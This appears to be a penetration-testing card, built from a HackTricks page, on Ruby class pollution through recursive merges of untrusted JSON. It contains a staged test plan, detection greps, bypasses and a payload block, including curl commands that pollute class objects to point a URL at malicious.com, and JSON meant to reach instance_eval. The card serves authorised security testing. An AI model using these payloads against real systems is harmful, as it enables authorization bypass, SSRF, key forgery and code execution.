# Ruby Class Pollution via Recursive Merge

`pentesting-web/deserialization/ruby-class-pollution.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/ruby-class-pollution.md)

> A recursive merge that treats untrusted JSON keys as object attributes (respond_to?/public_send + instance_variable_set + singleton_class.attr_accessor) lets an attacker shadow methods on an instance or a whole Class object, enabling authz bypass, SSRF, key tampering and RCE.

## Fire when you see (fingerprints)
- Ruby app parsing JSON/user input then recursively merging it into an object's attributes
- Code using respond_to?(key)/public_send(key)/send(key) with attacker-controlled keys
- instance_variable_set("@#{key}") + singleton_class.attr_accessor / self.class.attr_accessor in a merge loop
- Use of ActiveSupport deep_merge, Hashie::Mash deep_merge!, OpenStruct, recursive_merge
- Authorization decisions based on to_s / a reader method (e.g. if to_s=='Admin')
- Sinatra/Rails endpoint like POST /merge accepting arbitrary nested JSON


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm the recursive-merge-of-untrusted-keys shape — source grep for `respond_to?(key)`/`public_send(key)`/`send(key)` + `instance_variable_set`/`singleton_class…attr_accessor` inside a merge loop, or `deep_merge!`/`Hashie::Mash`/`OpenStruct`/`recursive_merge`; else black-box a JSON endpoint (e.g. `POST /merge`) that accepts arbitrary nested objects · *expect:* attacker-controlled KEYS (not just values) reach those calls · *→* pass: P1 · fail: class not present here, stop.
- [P0.2] controlled account/session; proxy on; if source is available note Ruby + merge library; baseline the candidate endpoint response.

**P1 · Surface mapping**
- [P1.1] run the three Detection greps (respond_to?/public_send/send · instance_variable_set/singleton_class/class_eval/instance_eval · deep_merge/Mash/OpenStruct) — list each merge sink and the object it merges into.
- [P1.2] enumerate endpoints that parse JSON then merge into an object (profile/settings update, import, `/merge`) — one line per {endpoint, object type, merge fn}.
- [P1.3] inventory READ gadgets downstream of each pollutable object — authz readers (`to_s`/role), HTTP-client URLs (SSRF), signing/crypto material, SQL fragments, file paths, serializer choices, eval inputs. Pollution is a WRITE primitive; a gadget READ is what makes it a finding.

**P2 · Detection probes**
- [P2.1] *trigger:* an authz decision based on `to_s`/a reader on a controlled object · *do:* send `{"to_s":"Admin",…}` (Payloads) · *expect:* the singleton reader shadows real `to_s` for that one object → authorize() path flips · *→* pass: P3 · fail: next.
- [P2.2] *trigger:* `Hashie::Mash` in use · *do:* `{"_":"Admin"}` (keys ending `_ ! ?` are mergeable exceptions) · *expect:* `_.to_s=='Admin'` satisfied · *→* pass: P3 · fail: next.
- [P2.3] *trigger:* merge can reach Class objects · *do:* `{"class":{"superclass":{"url":"http://<canary>"}}}` (Payloads) · *expect:* a process-wide behaviour change or app oracle flips (canary hit) — installs `@url` + singleton accessor on the class · *→* pass: P3 · fail: denylist on class/superclass → P5.2 alt traversal.

**P3 · Confirmation**
- [P3.1] *do:* baseline (unpolluted) vs the SAME request with ONE pollution key, reading the SAME gadget · *expect:* a deterministic flip of the gadget's observed value attributable only to that key — instance pollution scoped to one object · *→* pass: P4.
- [P3.2] *do:* for class-object pollution, pollute once then issue a CLEAN request to the SAME worker · *expect:* the polluted value persists across requests in that worker · *→* pass: P4. floor: this is a process-wide WRITE — confirm it, do not destabilize the worker to prove it.

**P4 · Exploitation ladder**
- [P4.1] authz/privesc: ride the `to_s`/role gadget to a fake admin role on your controlled object · *expect:* a privileged action authorizes for your account · floor: prove the authz flip on your own session; no privileged writes to shared state.
- [P4.2] SSRF: polluted HTTP-client destination → point at your canary (scope-permitting, cloud metadata) · *expect:* a server-side request to your URL · floor: canary only; one hit proves it.
- [P4.3] key tampering: pollute signing/encryption material → forge a signature/token the app accepts · *expect:* a token you minted validates · floor: demonstrate with your own session token.
- [P4.4] RCE: ONLY where a polluted value reaches eval/instance_eval/send/template/deser (e.g. `{"protected_methods":["puts 1"]}` → instance_eval in health_check) · *expect:* a benign unique marker executes · floor: proof-of-execution only — no shells, no file writes, no outbound beyond a canary.

**P5 · Escalation & chaining**
- [P5.1] class-object pollution is persistent + process-wide → cross-class poison via `{"class":{"superclass":{"superclass":{"subclasses":{…}}}}}` to reach a high-value class (e.g. KeySigner); from a polluted SQL fragment pivot to a deserialization sink (bi0sCTF chain) · pivot: an app oracle confirming the right subclass is selected · floor: SELECT-only / canary-only proofs. Related: deserialization chains, SSRF.
- [P5.2] denylist bypass: if `class/superclass/subclasses` are filtered, use library traversal paths, Hashie `_`/`_!`/`_?` exceptions, or deterministic `rotate` chains (Payloads) enumerating offsets 0..n-1 against the SAME worker · *expect:* reach the target class despite the filter.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture unpolluted baseline + polluted req/resp + the single changed key + before/after gadget read + (class pollution) the clean-request-still-polluted proof + HAR. Run the 8-gate. Severity = demonstrated ceiling at the SINK actually reached: authz flip = Medium/High, SSRF = High, key-forgery/RCE = Critical — never the primitive alone. Flag process-wide worker-state impact honestly without destabilizing it.

**P7 · Write-back**
- record confirmed / refuted (keys unreachable / denylist held) / blocked-by-control + which gadget was reached + evidence ref to this card's results and engagement memory; note `Class#subclasses` offsets are worker-specific (shift after reload/deploy) so re-derive chains next session.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** clean-context validator replays the stored merge on the SAME request with ONE pollution key and observes a deterministic flip of a downstream gadget's value attributable only to that key — for INSTANCE pollution the flip is scoped to the one object; for CLASS-OBJECT pollution the polluted value PERSISTS into a subsequent CLEAN request handled by the same worker (process-wide). The reached SINK is then confirmed by its own benign oracle. A pollution-write with NO gadget consuming the shadowed attr/method is a true negative (first-class refute), not a finding.
- **Success shapes:** instance pollution `{"to_s":"Admin"}` shadows the authz reader → `authorize` flips · Hashie::Mash `{"_":"Admin"}` (keys ending `_`/`!`/`?` are mergeable) · class-object pollution `{"class":{"superclass":{"url":"http://<canary>"}}}` installs `@url`+singleton accessor, shadowing the class reader process-wide · cross-class poison `{"class":{"superclass":{"superclass":{"subclasses":{…}}}}}` reaching a high-value class (e.g. KeySigner), with deterministic `rotate`-chain selection (bi0sCTF 2025) replacing noisy `sample`. Per-SINK confirm oracle: authz flip = a privileged action authorizes on YOUR session · SSRF = unique-token OOB callback from target egress to the polluted URL · key-tampering = a token YOU minted with the polluted signing material validates · RCE = a benign unique marker executes where a polluted value reaches `instance_eval`/`eval`/`send`/template/deser (`{"protected_methods":["puts 1"]}`→`health_check`). A denylist blocking `class`/`superclass`/`subclasses` AND every library/Hashie traversal path = true negative → refute (blocked-by-control).
- **Benign proof (floor):** own session; confirm the deterministic flip and (for class pollution) the clean-request-still-polluted persistence WITHOUT destabilising the worker; SSRF/RCE = canary/marker only — no shells, no file writes, no outbound beyond the canary; key-forgery shown with your own token; `Class#subclasses` offsets are worker-specific (shift after reload/deploy) so chains are re-derived, never carried across sessions.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: severity = the SINK actually reached, never the primitive alone — authz flip Medium/High, SSRF High, signing-key forgery / RCE Critical; a controllable leaf with NO reached gadget is Info/refute. Precondition (auth per the endpoint; prerequisites: attacker-controlled KEYS reach the merge + a readable downstream gadget) recorded separately.
- **Fallback:** clean deterministic oracle (baseline vs one-key flip + class-pollution cross-request persistence; per-sink OOB/marker/own-token confirm) — no judge.

**Dedup:** per-input · key = the recursive-merge sink (endpoint × merge routine — `respond_to?`+`instance_variable_set` loop / `deep_merge!` / Hashie::Mash / OpenStruct) — each merge sink is its own fix; the highest gadget reached off that sink is its demonstrated reach, not a separate finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- grep -RInE 'respond_to\?\(.*key|public_send\(.*key|send\(.*key' .
- grep -RInE 'instance_variable_set|singleton_class.*attr_accessor|class_eval|instance_eval' .
- grep -RInE 'deep_merge!?|recursive_merge|Mash|OpenStruct' .
- Confirm attacker-controlled KEYS (not just values) reach these calls; test nested objects (key becomes a method call only after traversal)
- Send {"class":{"superclass":{...}}} and observe process-wide behaviour change or an application oracle


## Exploitation
- Instance pollution: inject {"to_s":"Admin"} so authorize() passes (singleton reader shadows real to_s on one object)
- RCE via eval sink: {"protected_methods":["puts 1"]} reaches instance_eval in health_check
- Hashie::Mash special case: {"_":"Admin"} satisfies _.to_s=='Admin' (keys ending _,!,? are mergeable exceptions)
- Class-object pollution: {"class":{"superclass":{"url":"http://malicious.com"}}} installs @url + singleton url accessor on Person, shadowing the class reader process-wide
- Cross-class poison: {"class":{"superclass":{"superclass":{"subclasses":{"sample":{"signing_key":"injected"}}}}}} brute-forces until sample returns target class (e.g. KeySigner)


## Escalation
- Authorization/privilege escalation (fake admin role)
- SSRF via polluted HTTP client destination URL
- Signing/encryption key tampering -> forge signatures
- RCE when polluted value reaches instance_eval/eval/send/template/deserialization sink
- Make a fixed SQL query attacker-controlled (bi0sCTF chain) then pivot to deserialization
- Persistent process-wide effect: class-object pollution survives across all requests in that worker


## Bypasses
- Denylist of only class/superclass/subclasses is brittle — library methods expose alternative traversal paths
- Hashie method-replacement guard bypassed via _ / _! / _? exception attributes
- Deterministic subclass selection with rotate chains (bi0sCTF 2025): {"subclasses":{"rotate":{...{"first":tail}}}} replaces noisy random sample; enumerate offsets 0..n-1 against the SAME worker


## Payloads
```
{"to_s":"Admin","name":"Jane","details":{"location":{"city":"X"}}}
{"protected_methods":["puts 1"]}
{"_":"Admin"}
curl -d '{"class":{"superclass":{"url":"http://malicious.com"}}}' http://t/merge
curl -d '{"class":{"superclass":{"superclass":{"subclasses":{"sample":{"signing_key":"injected"}}}}}}' http://t/merge
{"class":{"superclass":{"superclass":{"subclasses":{"rotate":{"rotate":{"first":{"signing_key":"injected"}}}}}}}}
```


## Tools
- ruby
- curl
- custom JSON payload generator (rotate_payload.rb)


## Notes
- Pollution is a data-WRITE primitive, not automatically RCE — trace every READ of the shadowed method/attr for a gadget
- High-value gadgets: HTTP destinations (SSRF), signing/crypto material, auth roles, SQL fragments, file paths, serializer choices, dynamic-eval inputs
- Class#subclasses ordering depends on classes loaded in the worker — offsets shift after lazy loading/reload/deploy/across processes; generate chains against one worker and use an app oracle
- sample approach is noisy (may add accessors to unrelated classes, raise, destabilize worker); rotate makes selection reproducible but still has side effects on wrong candidates
- Hardening: keep input as plain hashes, copy only allowlisted leaves into named setters, never derive accessor names from keys, reject unknown keys/excessive depth


## Related
- deserialization (index)
- prototype pollution (JS analogue)
- SSRF
- deserialization chains
